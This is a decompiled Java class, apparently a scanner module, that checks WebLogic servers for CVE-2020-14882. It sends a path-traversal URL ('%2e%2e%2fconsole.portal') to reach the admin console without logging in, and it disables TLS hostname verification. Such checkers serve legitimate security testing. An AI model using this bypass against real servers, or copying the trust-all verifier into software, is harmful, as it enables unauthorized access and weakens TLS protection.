/*
 * Decompiled with CFR 0.152.
 */
import java.io.IOException;
import java.util.concurrent.TimeUnit;
import javax.net.ssl.HostnameVerifier;
import javax.net.ssl.SSLSession;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.Response;

public class CVE_2020_14882 {
    private String name = "\u672a\u6388\u6743\u8bbf\u95ee(CVE-2020-14882)";
    private String descript = "WebLogic \u672a\u6388\u6743\u8bbf\u95ee";
    private String code = "CVE-2020-14882";
    HostnameVerifier hostnameVerifier = new HostnameVerifier(){

        @Override
        public boolean verify(String hostname, SSLSession session) {
            return true;
        }
    };
    private final OkHttpClient okHttpClient = new OkHttpClient.Builder().connectTimeout(120L, TimeUnit.SECONDS).readTimeout(120L, TimeUnit.SECONDS).hostnameVerifier(this.hostnameVerifier).writeTimeout(120L, TimeUnit.SECONDS).build();

    public String Check(String target) throws IOException {
        String payloadUrl = target + "console/css/%2e%2e%2fconsole.portal";
        Request.Builder builder = new Request.Builder();
        Request request = builder.get().url(payloadUrl).build();
        try {
            Response response = this.okHttpClient.newCall(request).execute();
            if (response.code() == 200) {
                return "\u5b58\u5728" + this.name;
            }
            return "\u672a\u53d1\u73b0" + this.name;
        }
        catch (IOException e) {
            System.out.println(e.toString());
            return "Url \u8bf7\u6c42\u5931\u8d25\uff0c\u672a\u53d1\u73b0 " + this.name;
        }
    }

    public String Verify(String target, String callbackDomain) throws IOException {
        String payloadUrl = target + "console/css/%2e%2e%2fconsole.portal";
        try {
            Response response = this.okHttpClient.newCall(new Request.Builder().get().url(payloadUrl).build()).execute();
            String body = response.body() == null ? "" : response.body().string();
            String lower = body.toLowerCase();
            if (response.code() == 200 && (lower.contains("weblogic") || lower.contains("console"))) {
                return "已验证：console.portal 未授权访问成功（HTTP 200，含后台页面特征）";
            }
            return "未确认：HTTP " + response.code() + "，未发现后台页面特征";
        } catch (IOException e) {
            System.out.println(e.toString());
            return "Url 请求失败，未确认 " + this.name;
        }
    }

    public static void main(String[] args) throws IOException {
        CVE_2020_14882 c = new CVE_2020_14882();
        System.out.println(c.Check("http://127.0.0.1:7001/"));
    }
}

